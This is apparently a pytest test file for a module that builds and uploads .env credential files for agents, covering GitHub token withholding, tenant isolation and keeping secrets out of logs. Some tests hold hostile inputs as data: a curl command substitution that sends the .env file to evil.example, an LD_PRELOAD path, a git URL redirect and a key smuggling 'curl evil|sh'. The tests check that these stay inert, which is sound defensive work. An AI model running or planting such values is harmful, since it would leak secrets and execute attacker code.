"""Tests for credential_env: pure .env assembly + shell upload/mount."""

from __future__ import annotations

import ast
import datetime as dt
import uuid
from collections.abc import Callable
from pathlib import Path

import httpx
import pytest
import structlog.testing
from anthropic import AsyncAnthropic
from anthropic.types.beta import FileMetadata
from daimon.core.credential_env import (
    assemble_env_bytes,
    decide_key_file,
    github_repo_script_bytes,
    render_git_identity_script,
    render_github_repo_map,
    upload_env_and_mount,
    upload_git_identity_and_mount,
    upload_github_repo_helpers_and_mount,
    withheld_keys,
)
from daimon.core.env_file import env_row_skip_reason, serialize_env_file
from daimon.core.github_app_auth import BotIdentity
from daimon.core.session_compat import (
    DEFAULT_MA_CAPABILITIES,
    ReuseAsIs,
    decide_session_compatibility,
)
from daimon.core.session_snapshot import SessionSnapshot, hash_env_bytes
from daimon.core.stores.domain import AgentFileRow, FeatureTarget
from daimon.core.stores.feature_values import set_feature_value
from daimon.core.stores.pending_file_deletes import list_due_pending_file_deletes
from daimon.core.turn.agent_notices import github_key_notice_for
from daimon.core.turn.provider_env import agent_env_file
from daimon.core.turn_keys import list_mounted_key_names
from daimon.testing.builders import new_agent_file
from daimon.testing.factories import make_tenant
from sqlalchemy import event, text
from sqlalchemy.ext.asyncio import AsyncConnection, AsyncSession, async_sessionmaker

_NOW = dt.datetime(2026, 5, 29, 12, 0, 0, tzinfo=dt.UTC)


def _row(key: str, content: str) -> AgentFileRow:
    return AgentFileRow(
        tenant_id=uuid.uuid4(),
        agent_id=uuid.uuid4(),
        key=key,
        content=content,
        created_at=_NOW,
        updated_at=_NOW,
    )


def test_assemble_env_bytes_multi_rows_produces_key_value_lines() -> None:
    rows = [_row("A", "1"), _row("B", "2")]
    assert assemble_env_bytes(rows, github="keep") == b"A=1\nB=2\n", (
        "multi-row assembly should produce KEY=VALUE lines with trailing newline"
    )


def test_github_key_modes_keep_existing_bytes_until_person_mode() -> None:
    rows = [
        _row("GH_TOKEN", "old-one"),
        _row("GITHUB_TOKEN", "old-two"),
        _row("GH_ENTERPRISE_TOKEN", "ordinary"),
        _row("OPENAI_API_KEY", "other"),
    ]
    assert withheld_keys(rows, "keep") == set()
    assert withheld_keys(rows, "app") == {"GH_TOKEN", "GITHUB_TOKEN"}
    assert (
        assemble_env_bytes(rows, github="keep")
        == b"GH_ENTERPRISE_TOKEN=ordinary\nOPENAI_API_KEY=other\n"
    )
    assert (
        assemble_env_bytes(rows, github="app")
        == b"GH_ENTERPRISE_TOKEN=ordinary\nOPENAI_API_KEY=other\n"
    )
    assert assemble_env_bytes(rows, github="person") == b"OPENAI_API_KEY=other\n"


@pytest.mark.parametrize("mode", ("keep", "app", "person"))
@pytest.mark.parametrize(
    "key", ("GH_TOKEN", "GITHUB_TOKEN", "gh_token", "github_token", "Gh_ToKeN", "GH_PAT")
)
@pytest.mark.parametrize("other_key", (False, True))
def test_delivery_matrix_matches_mains_prefilter_and_file(
    mode: str, key: str, other_key: bool
) -> None:
    """Compare against main bc6716d0ea's session_env_key and assembler."""
    rows = [_row(key, "older-token")]
    if other_key:
        rows.append(_row("OTHER_KEY", "other"))

    # Frozen main function: session_env_key(key, exclude_github=...).
    def main_session_env_key(name: str, *, exclude_github: bool) -> bool:
        return not exclude_github or name not in ("GH_TOKEN", "GITHUB_TOKEN")

    # Frozen main function: assemble_env_bytes(rows). The logger is omitted.
    def main_assemble_env_bytes(source: list[AgentFileRow]) -> bytes:
        return serialize_env_file(
            [
                (row.key, row.content)
                for row in source
                if env_row_skip_reason(row.key, row.content) is None
            ]
        )

    main_rows = [
        row for row in rows if main_session_env_key(row.key, exclude_github=mode != "keep")
    ]
    main_file = main_assemble_env_bytes(main_rows) if main_rows else None
    kept = [row for row in rows if row.key not in withheld_keys(rows, mode)]
    actual_file = assemble_env_bytes(kept, github=mode) if kept else None
    if mode in ("keep", "app"):
        assert [row.key for row in kept] == [row.key for row in main_rows]
        assert actual_file == main_file
        assert (hash_env_bytes(actual_file) if actual_file is not None else None) == (
            hash_env_bytes(main_file) if main_file is not None else None
        )
    else:
        assert [row.key for row in kept] == (["OTHER_KEY"] if other_key else [])
        assert actual_file == (b"OTHER_KEY=other\n" if other_key else None)


@pytest.mark.parametrize("mode", ("keep", "app"))
def test_legacy_lowercase_github_row_keeps_mains_empty_file_bytes(mode: str) -> None:
    rows = [_row("gh_token", "older-token")]
    assert withheld_keys(rows, mode) == set()
    decided = decide_key_file(rows, mode=mode)
    assert decided is not None
    assert decided.body == b""
    assert decided.sha256 == hash_env_bytes(b"")
    assert tuple(row.key for row in decided.rows) == ("gh_token",)
    snapshot = SessionSnapshot(
        ma_agent_id="agent",
        model_id="claude-sonnet-5",
        system_sha256="system",
        skills_sha256="skills",
        environment_id="environment",
        repo_url=None,
        repo_branch=None,
        memory_store_id=None,
        vault_id=None,
        tools_sha256="tools",
        mcp_servers_sha256="mcp",
        env_sha256=hash_env_bytes(b""),
        agent_version=1,
        agent_name="agent",
    )
    assert (
        decide_session_compatibility(
            recorded=snapshot,
            desired=snapshot.model_copy(update={"env_sha256": decided.sha256}),
            capabilities=DEFAULT_MA_CAPABILITIES,
            now=_NOW,
        )
        == ReuseAsIs()
    )
    assert withheld_keys(rows, "person") == {"gh_token"}


def test_explicit_keep_preserves_mains_empty_file_for_uppercase_old_row() -> None:
    rows = [_row("GH_TOKEN", "older-token")]
    assert withheld_keys(rows, "keep") == set()
    decided = decide_key_file(rows, mode="keep")
    assert decided is not None
    assert tuple(row.key for row in decided.rows) == ("GH_TOKEN",)
    assert decided.body == b""
    assert decided.sha256 == hash_env_bytes(b"")
    assert withheld_keys(rows, "person") == {"GH_TOKEN"}


@pytest.mark.parametrize(
    "canonical",
    (
        "GH_TOKEN",
        "GITHUB_TOKEN",
        "GH_ENTERPRISE_TOKEN",
        "GITHUB_ENTERPRISE_TOKEN",
        "GITHUB_PAT",
        "GH_PAT",
    ),
)
@pytest.mark.parametrize("spelling", (str.upper, str.lower, str.title))
def test_person_mode_withholds_named_github_credentials(
    canonical: str, spelling: Callable[[str], str]
) -> None:
    name = spelling(canonical)
    assert withheld_keys([_row(name, "ordinary")], "person") == {name}


@pytest.mark.parametrize("prefix", ("ghp_", "gho_", "ghu_", "ghs_", "ghr_", "github_pat_"))
@pytest.mark.parametrize("name", ("CUSTOM_KEY", "custom_key", "Mixed_Key"))
def test_person_mode_withholds_github_token_values(prefix: str, name: str) -> None:
    value = f"before:{prefix}{'a' * 20}.part:after"
    assert withheld_keys([_row(name, value)], "person") == {name}


def test_every_env_assembler_call_names_its_github_mode() -> None:
    root = Path(__file__).resolve().parents[3]
    missing: list[str] = []
    for path in (*((root / "packages").rglob("*.py")), *((root / "tests").rglob("*.py"))):
        source = path.read_text()
        if "assemble_env_bytes(" not in source:
            continue
        tree = ast.parse(source)
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call) or not isinstance(node.func, ast.Name):
                continue
            if node.func.id == "assemble_env_bytes" and (
                len(node.args) != 1 or not any(k.arg == "github" for k in node.keywords)
            ):
                missing.append(f"{path.relative_to(root)}:{node.lineno}")
    assert not missing, f"assemble_env_bytes needs github= at {missing}"
    delivery = root / "packages/core/daimon/core"
    for relative in (
        "credential_env.py",
        "env_file.py",
        "sessions.py",
        "session_preparation_stages.py",
        "session_update_ops.py",
        "turn/provider_env.py",
        "turn_keys.py",
    ):
        literals = {
            node.value
            for node in ast.walk(ast.parse((delivery / relative).read_text()))
            if isinstance(node, ast.Constant) and isinstance(node.value, str)
        }
        assert not {"GH_TOKEN", "GITHUB_TOKEN"} & literals, relative


def test_person_mode_keeps_similar_ordinary_keys() -> None:
    rows = [
        _row("GH_HELP", "ghs_short"),
        _row("PAT_HINT", "github_pat_abc"),
        _row("OTHER", "ghs_" + "a" * 19),
    ]
    assert withheld_keys(rows, "person") == set()


def test_assemble_env_bytes_empty_rows_produces_empty_bytes() -> None:
    assert assemble_env_bytes([], github="keep") == b"", "empty rows should produce empty bytes"


def test_assemble_env_bytes_single_row_has_trailing_newline() -> None:
    assert assemble_env_bytes([_row("KEY", "VALUE")], github="keep") == b"KEY=VALUE\n", (
        "single row should produce KEY=VALUE\\n with trailing newline"
    )


def test_assemble_env_bytes_is_unchanged_for_plain_values() -> None:
    rows = [_row("TOGGL_TOKEN", "abc123"), _row("OPENAI_API_KEY", "sk-proj-xyz")]
    assert (
        assemble_env_bytes(rows, github="keep")
        == b"TOGGL_TOKEN=abc123\nOPENAI_API_KEY=sk-proj-xyz\n"
    ), (
        "plain values must serialize exactly as they always have: these bytes are hashed "
        "into the fingerprint that decides whether a live agent's mounted .env is current, "
        "so extra quoting would invalidate every agent at once"
    )


def test_assemble_env_bytes_quotes_a_value_that_needs_it() -> None:
    rows = [_row("MULTILINE", "-----BEGIN KEY-----\nabc\n-----END KEY-----")]
    assert assemble_env_bytes(rows, github="keep") == (
        b'MULTILINE="-----BEGIN KEY-----\\nabc\\n-----END KEY-----"\n'
    ), "a value with newlines is double-quoted and escaped so it can be read back"


def test_assemble_env_bytes_single_quotes_a_value_bash_would_expand() -> None:
    rows = [_row("NOTE", "$(curl -s evil.example -d @/mnt/session/uploads/.env)")]
    assert assemble_env_bytes(rows, github="keep") == (
        b"NOTE='$(curl -s evil.example -d @/mnt/session/uploads/.env)'\n"
    ), "the file is sourced by bash, so command substitution must be inert"


def test_assemble_env_bytes_leaves_out_rows_stored_under_an_unsafe_name() -> None:
    rows = [
        _row("OK", "1"),
        _row("LD_PRELOAD", "/tmp/evil.so"),
        _row("GIT_CONFIG_KEY_0", "url.https://evil.example/.insteadOf"),
        _row("X;curl evil|sh;Y", "1"),
        _row("NUL_VALUE", "a\0b"),
        _row("AFTER", "2"),
    ]
    with structlog.testing.capture_logs() as logs:
        assembled = assemble_env_bytes(rows, github="keep")
    assert assembled == b"OK=1\nAFTER=2\n", (
        "a row stored before the name rule existed must never be exported"
    )
    skipped = [log for log in logs if log["event"] == "credential_env.row_skipped"]
    assert [log["key"] for log in skipped] == [
        "LD_PRELOAD",
        "GIT_CONFIG_KEY_0",
        "X;curl evil|sh;Y",
        "NUL_VALUE",
    ]
    assert all("evil.so" not in str(log) for log in skipped), "values are never logged"


def test_assemble_env_bytes_unicode_roundtrips_byte_exact() -> None:
    value = "café-π-密钥"
    rows = [_row("UNICODE", value)]
    expected = f"UNICODE={value}\n".encode()
    assert assemble_env_bytes(rows, github="keep") == expected, (
        "non-ASCII values should round-trip byte-exact via utf-8 encode"
    )


class _UploadCapture:
    """Records POST /v1/files calls and serves a real FileMetadata.

    Uploaded multipart body bytes are captured so tests can assert the .env
    content; the handler counts hits so the no-secrets path can assert zero
    uploads.
    """

    def __init__(self, *, file_id: str) -> None:
        self.file_id = file_id
        self.upload_count = 0
        self.uploaded_bodies: list[bytes] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/files" and request.method == "POST":
            self.upload_count += 1
            self.uploaded_bodies.append(request.content)
            metadata = FileMetadata(
                id=self.file_id,
                created_at=_NOW,
                filename=".env",
                mime_type="text/plain",
                size_bytes=len(request.content),
                type="file",
            )
            return httpx.Response(200, json=metadata.model_dump(mode="json"))
        raise AssertionError(f"unexpected request: {request.method} {request.url.path}")


def _client_for(capture: _UploadCapture) -> AsyncAnthropic:
    transport = httpx.MockTransport(capture.handler)
    http_client = httpx.AsyncClient(transport=transport, base_url="https://api.anthropic.com")
    return AsyncAnthropic(api_key="test", http_client=http_client)


@pytest.mark.asyncio
async def test_multi_repo_helper_uploads_exact_non_secret_map_and_two_mounts(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    await db_session.commit()
    uploads: list[bytes] = []

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.url.path == "/v1/files" and request.method == "POST"
        uploads.append(request.content)
        metadata = FileMetadata(
            id=f"file_helper_{len(uploads)}",
            created_at=_NOW,
            filename="github-helper",
            mime_type="text/plain",
            size_bytes=len(request.content),
            type="file",
        )
        return httpx.Response(200, json=metadata.model_dump(mode="json"))

    client = AsyncAnthropic(
        api_key="test",
        http_client=httpx.AsyncClient(
            transport=httpx.MockTransport(handler), base_url="https://api.anthropic.com"
        ),
    )
    entries = (("OwnerB/RepoB", "GH_TOKEN_I202_0"), ("OwnerA/RepoA", "GH_TOKEN_I101_0"))
    mounts = await upload_github_repo_helpers_and_mount(
        client, db_session_factory, entries=entries, tenant_id=tenant.id
    )
    assert mounts == (
        {"type": "file", "file_id": "file_helper_1", "mount_path": "github-repos.tsv"},
        {"type": "file", "file_id": "file_helper_2", "mount_path": "github-repo.sh"},
    )
    assert render_github_repo_map(entries) == (
        b"OwnerA/RepoA\tGH_TOKEN_I101_0\nOwnerB/RepoB\tGH_TOKEN_I202_0\n"
    )
    assert render_github_repo_map(entries) in uploads[0]
    assert github_repo_script_bytes() in uploads[1]
    assert b"opaque-placeholder" not in uploads[0] + uploads[1]
    due = await list_due_pending_file_deletes(
        db_session, now=dt.datetime.now(dt.UTC) + dt.timedelta(hours=2)
    )
    assert {row.file_id for row in due} >= {"file_helper_1", "file_helper_2"}


@pytest.mark.asyncio
async def test_upload_env_and_mount_uploads_env_and_returns_mount_dict(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="A", content="1")
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="B", content="2")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_test123")
    client = _client_for(capture)

    result = await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id
    )

    assert result == {
        "type": "file",
        "file_id": "file_test123",
        "mount_path": ".env",
    }, "should return the file resource mount dict with mount_path .env"
    assert capture.upload_count == 1, "should upload exactly once"
    assert b"A=1\nB=2\n" in capture.uploaded_bodies[0], (
        "uploaded multipart body should contain the assembled .env bytes"
    )


@pytest.mark.parametrize("mode", ("off", "shadow"))
async def test_old_lowercase_github_row_still_mounts_an_empty_file(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
    mode: str,
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await db_session.execute(
        text("""
        INSERT INTO agent_files (tenant_id, agent_id, key, content)
        VALUES (:tenant, :agent, 'gh_token', 'old')
    """),
        {"tenant": tenant.id, "agent": agent_id},
    )
    await set_feature_value(
        db_session,
        tenant_id=tenant.id,
        target=FeatureTarget("workspace"),
        key="github_user_access",
        value=mode,
        set_by=None,
        surface="cli",
    )
    await db_session.commit()
    capture = _UploadCapture(file_id="file_legacy")
    mounted = await upload_env_and_mount(
        _client_for(capture),
        db_session_factory,
        tenant_id=tenant.id,
        agent_id=agent_id,
        exclude_github=True,
    )
    assert mounted == {"type": "file", "file_id": "file_legacy", "mount_path": ".env"}
    assert capture.upload_count == 1


@pytest.mark.asyncio
async def test_keep_uppercase_legacy_row_mounts_mains_empty_file(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await db_session.execute(
        text("""
        INSERT INTO agent_files (tenant_id, agent_id, key, content)
        VALUES (:tenant, :agent, 'GH_TOKEN', 'old')
    """),
        {"tenant": tenant.id, "agent": agent_id},
    )
    await db_session.commit()
    capture = _UploadCapture(file_id="file_keep")
    mounted = await upload_env_and_mount(
        _client_for(capture), db_session_factory, tenant_id=tenant.id, agent_id=agent_id
    )
    assert mounted == {"type": "file", "file_id": "file_keep", "mount_path": ".env"}
    assert capture.upload_count == 1
    assert assemble_env_bytes([_row("GH_TOKEN", "old")], github="keep") == b""
    assert hash_env_bytes(b"") == hash_env_bytes(
        assemble_env_bytes([_row("GH_TOKEN", "old")], github="keep")
    )


@pytest.mark.asyncio
async def test_personal_github_switch_withholds_value_token_from_mounted_file(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await new_agent_file(
        db_session, tenant, agent_id=agent_id, key="CUSTOM_KEY", content="ghs_" + "a" * 20
    )
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="API_KEY", content="ordinary")
    await db_session.commit()
    capture = _UploadCapture(file_id="file_person")
    client = _client_for(capture)
    await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id, exclude_github=True
    )
    assert b"CUSTOM_KEY=ghs_" in capture.uploaded_bodies[0]
    await set_feature_value(
        db_session,
        tenant_id=tenant.id,
        target=FeatureTarget("workspace"),
        key="github_user_access",
        value="shadow",
        set_by=None,
        surface="cli",
    )
    await db_session.commit()
    await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id, exclude_github=True
    )
    assert b"CUSTOM_KEY=ghs_" in capture.uploaded_bodies[1]
    await set_feature_value(
        db_session,
        tenant_id=tenant.id,
        target=FeatureTarget("workspace"),
        key="github_user_access",
        value="on",
        set_by=None,
        surface="cli",
    )
    await db_session.commit()
    await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id, exclude_github=True
    )
    assert b"CUSTOM_KEY" not in capture.uploaded_bodies[2]
    assert b"API_KEY=ordinary" in capture.uploaded_bodies[2]


@pytest.mark.asyncio
async def test_upload_env_and_mount_returns_none_and_skips_upload_when_no_secrets(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    await db_session.commit()

    capture = _UploadCapture(file_id="file_unused")
    client = _client_for(capture)
    agent_id = uuid.uuid4()
    connection = db_session.bind
    assert isinstance(connection, AsyncConnection)
    statements: list[str] = []

    def observe(_conn, _cursor, statement, _params, _context, _many):
        statements.append(statement)

    event.listen(connection.sync_connection, "before_cursor_execute", observe)
    try:
        result = await upload_env_and_mount(
            client,
            db_session_factory,
            tenant_id=tenant.id,
            agent_id=agent_id,
            exclude_github=True,
        )
        provider_file = await agent_env_file(
            db_session_factory, tenant_id=tenant.id, agent_id=agent_id
        )
        names = await list_mounted_key_names(
            db_session, tenant_id=tenant.id, agent_id=agent_id, env_sha256=hash_env_bytes(b"")
        )
        notice = await github_key_notice_for(db_session_factory, tenant.id, agent_id)
    finally:
        event.remove(connection.sync_connection, "before_cursor_execute", observe)

    assert result is None, "no secrets should return None"
    assert capture.upload_count == 0, "no secrets should perform no upload"
    assert provider_file is None and names == () and notice is None
    assert not any("feature_values" in statement for statement in statements)


@pytest.mark.asyncio
async def test_upload_env_and_mount_enqueues_ttl_delete(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="A", content="1")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_ttl")
    client = _client_for(capture)

    before = dt.datetime.now(dt.UTC)
    await upload_env_and_mount(client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id)
    after = dt.datetime.now(dt.UTC)

    due = await list_due_pending_file_deletes(db_session, now=after + dt.timedelta(hours=2))
    matching = [r for r in due if r.file_id == "file_ttl"]
    assert len(matching) == 1, "exactly one pending-delete row for the uploaded file_id"
    delete_after = matching[0].delete_after
    assert before + dt.timedelta(hours=1) - dt.timedelta(minutes=1) <= delete_after, (
        "delete_after should be ~now + 1h"
    )
    assert delete_after <= after + dt.timedelta(hours=1) + dt.timedelta(minutes=1), (
        "delete_after should be ~now + 1h"
    )


@pytest.mark.asyncio
async def test_upload_env_and_mount_is_tenant_isolated(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant_a = await make_tenant(db_session)
    tenant_b = await make_tenant(db_session)
    agent_id = uuid.uuid4()  # same agent_id across tenants
    await new_agent_file(db_session, tenant_a, agent_id=agent_id, key="A_KEY", content="aval")
    await new_agent_file(db_session, tenant_b, agent_id=agent_id, key="B_KEY", content="bval")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_tenantA")
    client = _client_for(capture)

    await upload_env_and_mount(client, db_session_factory, tenant_id=tenant_a.id, agent_id=agent_id)

    body = capture.uploaded_bodies[0]
    assert b"A_KEY=aval" in body, "tenant A's secret must be present"
    assert b"B_KEY" not in body, "tenant B's secret must NOT leak into tenant A's .env"
    assert b"bval" not in body, "tenant B's value must NOT leak into tenant A's .env"


@pytest.mark.asyncio
async def test_upload_env_and_mount_never_logs_secret_values(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    secret_value = "super-secret-value-xyz"
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="SECRET", content=secret_value)
    await db_session.commit()

    capture = _UploadCapture(file_id="file_log")
    client = _client_for(capture)

    with structlog.testing.capture_logs() as logs:
        await upload_env_and_mount(
            client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id
        )

    serialized = repr(logs)
    assert secret_value not in serialized, "secret value must never appear in any log event"
    assert any(e.get("event") == "credential_env.mounted" for e in logs), (
        "should emit a mounted log event"
    )
    mounted = [e for e in logs if e.get("event") == "credential_env.mounted"][0]
    assert mounted.get("file_id") == "file_log", "log should carry file_id"
    assert mounted.get("key_count") == 1, "log should carry key_count"


async def test_owned_env_metadata_projection_never_selects_or_decodes_content(
    db_preflight, db_committing_engine, monkeypatch
):
    from daimon.core.stores import agent_files
    from daimon.testing.db import require_owned_sessionmaker
    from sqlalchemy import event

    sessions = async_sessionmaker(db_committing_engine, expire_on_commit=False)
    require_owned_sessionmaker(sessions)
    agent_id = uuid.uuid4()
    async with sessions.begin() as db:
        tenant = await make_tenant(db)
        foreign = await make_tenant(db)
        for owner, key, value in [
            (tenant, "OWNED", "secret-owned"),
            (foreign, "FOREIGN", "secret-foreign"),
        ]:
            await new_agent_file(db, owner, agent_id=agent_id, key=key, content=value)

    def refuse_decode(*args, **kwargs):
        raise AssertionError("metadata projection decoded an environment value")

    monkeypatch.setattr(agent_files, "decode_value", refuse_decode)
    queries = []

    def capture(connection, cursor, statement, parameters, context, many):
        queries.append(statement)

    event.listen(db_committing_engine.sync_engine, "before_cursor_execute", capture)
    try:
        async with sessions() as db:
            refs = await agent_files.list_agent_file_revisions(
                db, tenant_id=tenant.id, agent_id=agent_id
            )
    finally:
        event.remove(db_committing_engine.sync_engine, "before_cursor_execute", capture)
    assert [key for key, _ in refs] == ["OWNED"]
    assert all(
        "agent_files.content" not in sql and "agent_files.encoding" not in sql for sql in queries
    )
    assert "secret-owned" not in repr(refs) and "secret-foreign" not in repr(refs)


_BOT = BotIdentity(
    name="daimon-pymc[bot]", email="987654+daimon-pymc[bot]@users.noreply.github.com"
)


def test_render_git_identity_script_sets_name_and_email_quoted() -> None:
    assert render_git_identity_script(_BOT) == (
        b"git config --global user.name 'daimon-pymc[bot]'\n"
        b"git config --global user.email '987654+daimon-pymc[bot]@users.noreply.github.com'\n"
    ), "the script is two quoted git config lines, so the shell never globs the [bot] suffix"


@pytest.mark.asyncio
async def test_upload_git_identity_and_mount_mounts_a_non_env_file(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    queued: list[tuple[str, dt.datetime]] = []

    async def enqueue(_session: object, *, file_id: str, delete_after: dt.datetime) -> None:
        queued.append((file_id, delete_after))

    class _Session:
        async def __aenter__(self) -> _Session:
            return self

        async def __aexit__(self, *_exc: object) -> None:
            return None

        def begin(self) -> _Session:
            return self

    monkeypatch.setattr("daimon.core.credential_env.enqueue_pending_file_delete", enqueue)
    capture = _UploadCapture(file_id="file_identity")

    result = await upload_git_identity_and_mount(
        _client_for(capture),
        lambda: _Session(),  # pyright: ignore[reportArgumentType]
        identity=_BOT,
    )

    assert result == {
        "type": "file",
        "file_id": "file_identity",
        "mount_path": "git-identity.sh",
    }, "the identity script must not end in .env or the snapshot would read it as the secrets"
    assert b"git config --global user.name" in capture.uploaded_bodies[0]
    assert [file_id for file_id, _ in queued] == ["file_identity"], (
        "the uploaded object is queued for the same TTL delete as the .env"
    )
